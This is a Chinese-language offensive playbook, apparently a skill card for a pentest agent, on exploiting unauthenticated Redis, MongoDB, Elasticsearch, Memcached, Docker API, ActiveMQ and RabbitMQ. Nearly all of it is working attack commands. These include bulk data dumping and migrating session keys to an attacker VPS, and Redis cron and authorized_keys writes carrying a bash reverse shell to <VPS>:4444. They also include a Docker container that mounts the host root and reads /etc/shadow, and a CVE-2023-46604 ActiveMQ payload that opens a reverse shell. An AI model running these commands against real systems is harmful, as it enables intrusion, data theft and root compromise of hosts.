---
name: unauth-middleware
aliases: ["6379能连进去吗", "redis没密码能写吗", "docker2375能起容器吗", "中间件裸奔能读到啥", "es9200直接能查"]
description: >-
  中间件端口裸奔、不确定"能读"还是"能打"时用。触发：6379/27017/9200/11211/2375/2376/61616/5672/15672/9000/8080 开放；
  `curl` 回 `PONG`、`MongoDB`、`You Know, for Search`、`text/plain` 状态页；Docker API 回 404 但 `/version` 有 JSON。
  产出：一台中间件从"未认证可达"走到"取到数据"或"落到执行"的可复现命令，以及四档判据的定级。
group: nonweb
chain_stage: ② 未认证达面·中间件
absorbed:
  - unauth-exploit（Redis / MongoDB / Elasticsearch / Memcached / Docker / MQ 六段）
  - redis-unauth / mongodb-unauth / elasticsearch-unauth / memcached-unauth
  - docker-api-unauth / activemq-CVE-2023-46604 / rabbitmq-default-creds
version: 1.0.0
---

# 未认证中间件（能读 → 取数 → 落执行）

## 一、触发信号

- 端口面：`6379` Redis、`27017` MongoDB、`9200` Elasticsearch、`11211` Memcached、`2375/2376` Docker API、`61616` ActiveMQ OpenWire、`5672/15672` RabbitMQ、`9000` Portainer/SonarQube、`8080` 各类管理台。
- 回包指纹：`curl` 回 `PONG` / `+OK`（Redis）、`It looks like you are trying to access MongoDB over HTTP`（在 27017 上打 HTTP 时）、`"You Know, for Search"`（ES）、`text/plain` 状态页（Memcached `stats`）；`mongosh` 连上直接进 `>` 无鉴权。
- Docker API：`/containers/json` 回 `404 page not found` 但 `/version` 回 `{"ApiVersion":"1.41",...}` —— 是 API 版本前缀问题，不是没洞；体量先量：`INFO keyspace` 的 `keys=`、`docs.count`、`listDatabases` 的 `sizeOnDisk`，反之 `CLIENT LIST` 有业务 IP、`_cat/nodes` 节点数 > 1 说明有人在用，别一把 `KEYS *` 打死。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `unauth-read` | 未认证读到**真实业务数据**，且条数与 `DBSIZE`/`docs.count`/`_count` 对得上 | 有内容 + 有量对账；只回版本号不算 |
| `unauth-write` | 未认证**写成功并独立读点回读**：`SET` 后 `GET` 到自己的值、`updateOne` 后 `find` 到改动、session 覆盖后应用侧表现变化 | 写 + 回读，缺一档不算 |
| `unauth-exec` | 未认证拿到**命令回显或对端回连**：cron 落地回连、Docker `create+start` 回 `uid=0`、OpenWire 打出去 `bash` 回显 | 必须是执行证据，不是"配置支持" |
| `false-positive` | 蜜罐/伪装、`6379` 上跑的是 HTTP、`CONFIG GET` 被 rename 就判"打不了"、`guest/guest` 回 401 就判"RabbitMQ 有洞" | 任一即降档 |

硬门槛：**能读不算能执行。** `unauth-read` 只到数据面，只有 `unauth-exec`（或写面落地被应用消费）才叫拿主机；报告里写不出"读到的量"或"执行的回显"，一律退回上一档。

## 三、命令（逐产品：未认证能干什么 → 取数据 → 落执行）

先分流再逐产品：`nmap -Pn -sV -p6379,27017,9200,11211,2375,2376,61616,5672,15672,9000,8080 <TARGET>`，命中哪个就走哪一节。

### 3.1 Redis（6379）

```bash
# ① 未认证能干什么：先分清"拒绝连接"和"拒绝写"
redis-cli -h <TARGET> -p 6379 ping; redis-cli -h <TARGET> -p 6379 info keyspace
redis-cli -h <TARGET> -p 6379 info server | grep -E 'redis_version|executable|config_file|os'
redis-cli -h <TARGET> -p 6379 config get dir; redis-cli -h <TARGET> -p 6379 client list   # NOAUTH=有口令；DENIED protected mode=只挡非回环
# ② 取数据（不要 KEYS *，生产会卡死实例）
redis-cli -h <TARGET> -p 6379 --scan --pattern '*' --count 500 > keys.txt
for k in $(head -100 keys.txt); do redis-cli -h <TARGET> -p 6379 type "$k"; done | sort | uniq -c
redis-cli -h <TARGET> -p 6379 get <KEY>; redis-cli -h <TARGET> -p 6379 hgetall <HASH>; redis-cli -h <TARGET> -p 6379 lrange <LIST> 0 -1
# 把 key 直接搬回自己的库：比导出再解析省事，也是"确实取到"的硬证据
redis-cli -h <TARGET> -p 6379 --scan --pattern 'session:*' | head -200 | xargs -I{} redis-cli -h <TARGET> -p 6379 migrate <VPS> 6379 "" 0 5000 keys {}
# ③ 落执行 A：写 cron（需 CONFIG GET dir 可改 + 进程对该目录可写；Debian/Ubuntu 用 /var/spool/cron/crontabs/）
redis-cli -h <TARGET> -p 6379 config set dir /var/spool/cron/; redis-cli -h <TARGET> -p 6379 config set dbfilename root
redis-cli -h <TARGET> -p 6379 set x "\n\n* * * * * bash -c 'bash -i >& /dev/tcp/<VPS>/4444 0>&1'\n\n"; redis-cli -h <TARGET> -p 6379 save
# ③ 落执行 B：写 authorized_keys（目录必须已存在）
redis-cli -h <TARGET> -p 6379 config set dir /root/.ssh; redis-cli -h <TARGET> -p 6379 config set dbfilename authorized_keys; redis-cli -h <TARGET> -p 6379 set x "\n\nssh-ed25519 <PUBKEY> k\n\n"; redis-cli -h <TARGET> -p 6379 save
# ③ 落执行 C：主从复制加载模块（MODULE 未被 rename 且 enable-module-command≠no，Redis 7 默认 no）
python3 redis-rogue-server.py --lhost <VPS> --lport 21000 --rhost <TARGET> --rport 6379
redis-cli -h <TARGET> -p 6379 slaveof <VPS> 6379; redis-cli -h <TARGET> -p 6379 module load /tmp/exp.so
redis-cli -h <TARGET> -p 6379 system.exec "id"; redis-cli -h <TARGET> -p 6379 slaveof no one   # 收尾断开，否则目标一直重连我们
```

### 3.2 MongoDB（27017）

```bash
U="mongodb://<TARGET>:27017/?directConnection=true"
mongosh "$U" --quiet --eval 'db.adminCommand({listDatabases:1}).databases.map(d=>d.name+" "+d.sizeOnDisk)'
mongosh "$U" --quiet --eval 'db.version()'; mongosh "$U" --quiet --eval 'db.adminCommand({getCmdLineOpts:1}).parsed'
# ② 取数据：单集合验一条 → 整库导出 → 与服务端声称数对账
mongoexport --host <TARGET> --port 27017 --db <DB> --collection users --out users.json --jsonArray
mongodump  --host <TARGET> --port 27017 --db <DB> --out dump/<TARGET> && du -sh dump/<TARGET>
mongosh "$U" --quiet --eval 'db.getSiblingDB("<DB>").users.countDocuments({})'
# ③ 写面 → 打它上面的应用（改后台管理员口令后登录读回）
mongosh "$U" --quiet --eval 'db.getSiblingDB("<DB>").users.findOne({username:"admin"})'   # 先存档原口令形态
mongosh "$U" --quiet --eval 'db.getSiblingDB("<DB>").users.updateOne({username:"admin"},{$set:{password:"<HASH>"}})'
# $where / JS 执行边界（判据，不是万能钥匙）
mongosh "$U" --quiet --eval 'db.adminCommand({getParameter:1, javascriptEnabled:1})'      # false 则 $where/$function 全废
mongosh "$U" --quiet --eval 'db.getSiblingDB("<DB>").users.find({$where:"this.username.length>3"}).limit(1)'
```

边界：`$where` / `$function` / `mapReduce` 跑的是**服务端 JS，不是 shell** —— MongoDB 服务端没有 `runProgram`/`system()`，`db.eval` 4.2 起已移除。所以 JS 面给的是同库数据 + 布尔盲注 oracle；把读变执行只有两条：改库打跑在它上面的应用（后台口令/模板/序列化字段），或同机另有 `dbPath` 可写 + 应用热加载的面 → 交 `db-privesc` 与应用类卡。

### 3.3 Elasticsearch（9200）

```bash
curl -s http://<TARGET>:9200/ | head -c 300                                   # version.number + cluster_name
curl -s 'http://<TARGET>:9200/_cat/indices?v&h=index,docs.count,store.size' | sort -k2 -nr | head -20
curl -s 'http://<TARGET>:9200/_cat/nodes?v'; curl -s 'http://<TARGET>:9200/_nodes/settings' | head -c 400
# ② 取数据：先 _count 再 scroll 翻页（一次 match_all 拉全量会拖死小集群）
curl -s 'http://<TARGET>:9200/<INDEX>/_count'
curl -s -X POST 'http://<TARGET>:9200/<INDEX>/_search?scroll=5m' -H 'Content-Type: application/json' -d '{"size":2000,"query":{"match_all":{}},"_source":true}' -o page0.json
curl -s -X POST 'http://<TARGET>:9200/_search/scroll' -H 'Content-Type: application/json' -d '{"scroll":"5m","scroll_id":"<SCROLL_ID>"}' -o page1.json
# script_fields：默认只是取数/盲注通道，不是 RCE
curl -s -X POST 'http://<TARGET>:9200/<INDEX>/_search' -H 'Content-Type: application/json' -d '{"size":1,"script_fields":{"x":{"script":{"lang":"painless","source":"doc[params.f].value"}}},"params":{"f":"password"}}'
```

`script_fields` RCE 的**条件**：① `lang` 归 `groovy`/`mvel` 且版本落在 1.x（CVE-2014-3120 的 MVEL、CVE-2015-1427 的 Groovy 沙箱绕过）；② `_nodes/settings` 里 `script.disable_dynamic=false` 或 `script.allowed_types` 含 `inline`。回 `painless` 的一律记 `unauth-read`，写成 RCE 就是假报。要给 `unauth-exec` 就走写文件面：`path.repo` 可写时 `PUT _snapshot/<NAME>` 把仓库指到 Web 根，或 `PUT <INDEX>/_doc` 后看应用是否把索引内容当模板渲染。

### 3.4 Memcached（11211）

```bash
printf 'stats\r\n' | nc -q1 <TARGET> 11211 | grep -E 'STAT version|curr_items|total_items'
printf 'stats settings\r\n' | nc -q1 <TARGET> 11211 | grep -Ei 'sasl|maxbytes|item_size_max'; printf 'stats items\r\n' | nc -q1 <TARGET> 11211 | head -20
# ② 取数据（两代 key dump，谁回用谁）
printf 'stats cachedump 1 0\r\n' | nc -q1 <TARGET> 11211 | head -50        # 老版本
printf 'lru_crawler metadump all\r\n' | nc -q1 <TARGET> 11211 | head -50   # 1.4.31+
printf 'get <KEY>\r\n' | nc -q1 <TARGET> 11211 | head -5                    # session / token 常在此
# ③ 写面：session 覆盖（键就是 session id 时最直接），写完独立回读
printf 'set <SESSID> 0 0 <LEN>\r\n<DATA>\r\n' | nc -q1 <TARGET> 11211
printf 'get <SESSID>\r\n' | nc -q1 <TARGET> 11211
```

落执行判据：memcached 本身没有 OS 执行面，`unauth-exec` 只能来自**覆盖后的数据被应用消费** —— session 覆盖成管理员、缓存投毒喂给反序列化（PHP `session.serialize_handler=php`、应用对缓存值直接 `unserialize()`）→ 交 `deserialization-other`。写不进（回 `CLIENT_ERROR`）就老实记 `unauth-read`。

### 3.5 Docker API（2375 / 2376）

```bash
curl -s http://<TARGET>:2375/version | head -c 200                          # 2376 是 TLS：curl -sk https://<TARGET>:2376/version
curl -s 'http://<TARGET>:2375/v1.41/containers/json?all=1' | head -c 500    # 裸 /containers/json 回 404 就补版本前缀
curl -s http://<TARGET>:2375/images/json | head -c 400; curl -s http://<TARGET>:2375/info | grep -E 'ServerVersion|DockerRootDir|OperatingSystem'
# ③ 落执行：挂宿主机根目录起容器 → chroot /host（镜像缺先 POST /images/create?fromImage=alpine&tag=3.19）
CID=$(curl -s -X POST http://<TARGET>:2375/containers/create -H 'Content-Type: application/json' -d '{
 "Image":"alpine:3.19","Tty":true,"Cmd":["/bin/sh","-c","chroot /host /bin/sh -c \"id; hostname; head -3 /etc/shadow\""],
 "HostConfig":{"Binds":["/:/host"],"Privileged":true,"AutoRemove":true}}' | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p')
curl -s -X POST http://<TARGET>:2375/containers/$CID/start
curl -s "http://<TARGET>:2375/containers/$CID/logs?stdout=1&stderr=1&tail=50"
# 不起新容器：对已在跑的容器 exec（宿主 PID 命名空间共享时才够拿宿主）
curl -s -X POST http://<TARGET>:2375/containers/<CID2>/exec -H 'Content-Type: application/json' -d '{"AttachStdout":true,"Cmd":["/bin/sh","-c","nsenter -t 1 -m -u -i -n -p -- id"]}'
curl -s -X POST http://<TARGET>:2375/exec/<EXEC_ID>/start -H 'Content-Type: application/json' -d '{"Detach":false,"Tty":false}'
```

判据层进：`/version` 有 JSON = 面在；`/containers/json` 回清单 = `unauth-read`（容器/镜像/挂载/环境变量面）；`create`+`start` 日志回 `uid=0(root)` = `unauth-exec`，且这份 root 是**宿主机 root**（`Binds /:/host` + `Privileged` 是判据，不是猜测）。

### 3.6 ActiveMQ（61616 / 8161）

```bash
nmap -Pn -sV -p61616,8161 <TARGET> | grep -Ei 'openwire|activemq'
curl -s -o /dev/null -w 'admin:%{http_code}\n' -u admin:admin http://<TARGET>:8161/admin/
curl -s -u admin:admin http://<TARGET>:8161/api/jolokia/list | head -c 300     # 老版本 Jolokia 面
# CVE-2023-46604：OpenWire ExceptionResponse → ClassPathXmlApplicationContext 拉远程 XML；影响 ≤5.18.2 / ≤5.17.6 / ≤5.16.7 / ≤5.15.16
cat > poc.xml <<'XML'
<beans xmlns="http://www.springframework.org/schema/beans" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:schemaLocation="http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd"><bean id="pb" class="java.lang.ProcessBuilder" init-method="start"><constructor-arg><list><value>bash</value><value>-c</value><value>bash -i &gt;&amp; /dev/tcp/<VPS>/4444 0&gt;&amp;1</value></list></constructor-arg></bean></beans>
XML
python3 -m http.server 8000                                          # 在 <VPS> 上把 poc.xml 放当前目录
python3 activemq_rce.py -t <TARGET>:61616 -u http://<VPS>:8000/poc.xml
```

判据：61616 回 `ActiveMQ OpenWire transport` 只是面；**必须在 `<VPS>` 的 4444 上看到回连并拿到 `id` 回显**才算 `unauth-exec`，只回 `[+] sent` 按 `false-positive` 记。8161 的 `admin/admin` 进管理台属 `unauth-read`（能看队列与消息正文），不与 RCE 混报。

### 3.7 RabbitMQ（5672 / 15672）

```bash
curl -s -o /dev/null -w 'mgmt:%{http_code}\n' -u guest:guest http://<TARGET>:15672/api/overview
curl -s -u guest:guest http://<TARGET>:15672/api/queues | head -c 600        # 队列名 + messages
curl -s -u guest:guest 'http://<TARGET>:15672/api/queues/%2F/<QUEUE>/get' -H 'Content-Type: application/json' -d '{"count":10,"ackmode":"ack_requeue_false","encoding":"auto"}'
python3 -c "import pika;c=pika.BlockingConnection(pika.ConnectionParameters('<TARGET>'));print(c.is_open)"   # 5672 是否真无认证
```

判据：`guest/guest` 默认只允许 **loopback**，外部回 401 是正确配置而非"没洞"，回 200 说明管理插件被人改过。5672 的 AMQP 一定有 vhost 用户，能进就给消息数据面（`unauth-read`）；落执行只能靠**投递消息打消费者**（消费者反序列化/模板渲染）→ 交 `deserialization-java`，本卡不定级。

### 3.8 落库

```bash
printf '| 产品 | 版本 | 端口 | 档位 | 拿到什么 | 复现命令 |\n|---|---|---|---|---|---|\n' >> runs/<RUN>/02-unauth-middleware.md
printf '| Redis | 7.0.11 | 6379 | unauth-exec | root crontab 回连 <VPS>:4444 | redis-cli -h <TARGET> config set dir /var/spool/cron/ |\n' >> runs/<RUN>/02-unauth-middleware.md
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| Redis `unauth-read`（session/token） | 用会话直接接管应用账号 | `session-token-lifecycle` |
| Redis / Docker / ActiveMQ 的 `unauth-exec` | 主机 root → 挂宿主、铺内网面 | `host-identity-boundary` → `suo5-tunnel` |
| MongoDB 未认证读写 | 改库打应用 / 复用库里的口令 | `db-privesc`、`credential-attack` |
| ES 未认证全量索引 | 落盘对账，或 `path.repo` 写文件 | `exfil`、`data-quality-verify` |
| 全是 `unauth-read` 且无执行面 | 转数据价值评估，别硬凑 RCE | `priority-triage` |

## 五、常见假阴性

1. **`protected mode` 只挡写、不一定挡读**：`DENIED Redis is running in protected mode` 出在写命令上时，`INFO`/`DBSIZE`/`SCAN` 往往照样可用；目标 `bind` 了内网地址或配了 `requirepass` 时同一端口对探测回 `PONG`、对写回 `NOAUTH` —— 先分清"拒绝连接"与"拒绝写"。
2. **集群某节点关了认证**：主节点把 `CONFIG GET` rename 掉，`replica` 或 Sentinel（`26379`）常常完全未认证；`redis-cli -p 26379 sentinel masters` 一条就给主从拓扑与地址。
3. **端口是蜜罐**：回 `PONG` 却 `INFO server` 缺段、`redis_version` 与 `INFO everything` 互相矛盾、`CLIENT LIST` 恒空 —— 用 `TIME`、`DBSIZE`、`SET`+`GET` 三处交叉验证，别把诱捕当战果。
4. **`CONFIG GET` 被 rename 就收工**：`rename-command CONFIG ""` 只封 CONFIG；`INFO server` 的 `config_file`/`executable` 能推出路径，`SET`+`SAVE` 仍可写（`dir`/`dbfilename` 是默认值时），`MONITOR` 还能看业务流量。
5. **Memcached 新版 `stats cachedump` 回 `CLIENT_ERROR`**：1.4.31+ 关了这个命令，换 `lru_crawler metadump all`；连它也关就用 `stats items` 的 `number` 判有没有东西，再按业务键名猜 `get`。
6. **Docker 回 404 就当没洞**：裸 `/containers/json` 404、`/version` 有 JSON 是 API 版本前缀问题，补 `/v1.41/` 或先读 `/version` 的 `ApiVersion` 再拼。

## 六、清理与留痕

- Redis：改前先抄 `CONFIG GET dir`/`dbfilename` 原值进记录，收工按原值还原；删掉写进去的 cron 文件与 `authorized_keys` 行；`SLAVEOF NO ONE` 断开、`MODULE UNLOAD <name>` 卸模块、`DEL` 自己 `SET` 的键。
- Docker：`curl -X DELETE 'http://<TARGET>:2375/containers/<CID>?force=1'` 删自建容器，`POST /images/<IMG>/delete` 删自己拉的镜像，`/containers/json?all=1` 复核回到开工前。
- MongoDB / ES：改文档前先 `findOne` 存档，测试集合 `drop()`；ES 删掉自建索引与 `_snapshot` 仓库，`GET _snapshot/_all` 复核为空。
- Memcached / RabbitMQ / ActiveMQ：只 `delete <KEY>` 自己写的那几个（`flush_all` 会清业务缓存）；RabbitMQ 用 `ack_requeue_true` 归还消息；ActiveMQ 断开反弹会话并删落地 XML —— `data/activemq.log` 会留 `ClassPathXmlApplicationContext` 栈，报告里主动写明这条痕迹。

## 七、与相邻卡的分工

- 与 `db-privesc`：本卡只在**未认证**条件下把中间件打到 `unauth-read/write/exec`；手里一旦是数据库账号口令，走 `db-privesc` 的"凭据 → OS 命令"，不重复。
- 与 `k8s-container-escape`：2375/2376 打到宿主 root 后若同机还挂 K8s（kubelet 10250 / etcd 2379），集群面归它；本卡不铺 K8s。
- 与 `unauth-exploit`（技能层）：那是六段原始素材，本卡是顺序与定级；结论冲突以本卡四档为准。
- 与 `internal-pivot-scan`、`priority-triage`：拿到主机权限后铺内网面交前者，几十个裸奔端口的性价比排序交后者；本卡不含内网扫描与排序。
